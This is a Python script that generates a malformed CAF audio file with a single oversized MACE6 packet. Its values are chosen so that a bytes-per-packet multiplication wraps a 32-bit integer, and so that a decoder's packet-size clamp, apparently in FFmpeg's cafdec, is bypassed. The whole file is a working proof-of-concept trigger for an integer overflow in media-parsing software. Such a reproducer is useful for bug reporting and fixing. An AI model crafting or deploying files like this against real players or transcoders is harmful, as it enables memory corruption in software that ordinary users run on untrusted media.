#!/usr/bin/env python3
# Generate a CAF file with one oversized MACE6 packet.
# CAF: caff + desc + pakt + data. The data chunk is sparse.
import struct, sys, os

OUT = sys.argv[1] if len(sys.argv) > 1 else "mace6_overflow.caf"
# 6 * bytes_per_packet wraps int32 to a small positive nb_samples.
BPP = 715_827_883          # 6 * BPP = 0x100000002 (mod 2^32 = 2)
FPP = 2                    # != 1 so cafdec does not clamp the packet to 4096
CHANNELS = 1
RATE = 22050.0

def be32(x): return struct.pack(">I", x & 0xffffffff)
def be64(x): return struct.pack(">Q", x & 0xffffffffffffffff)

header = bytearray()
header += b"caff" + struct.pack(">HH", 1, 0)
# Audio description chunk
desc = struct.pack(">d", RATE) + b"MAC6" + be32(0) + be32(BPP) + be32(FPP) + be32(CHANNELS) + be32(8)
header += b"desc" + be64(len(desc)) + desc
# Packet table: one constant-size packet
pakt = be64(1) + be64(FPP) + be32(0) + be32(0)
header += b"pakt" + be64(len(pakt)) + pakt
# Data chunk: 4-byte edit count + BPP bytes of samples
data_size = 4 + BPP
header += b"data" + be64(data_size) + be32(0)
with open(OUT, "wb") as f:
    f.write(header)
    f.seek(len(header) + BPP - 1)
    f.write(b"\0")
print(f"wrote {OUT}: logical={os.path.getsize(OUT)} bytes, header={len(header)} bytes, disk={os.stat(OUT).st_blocks*512} bytes")
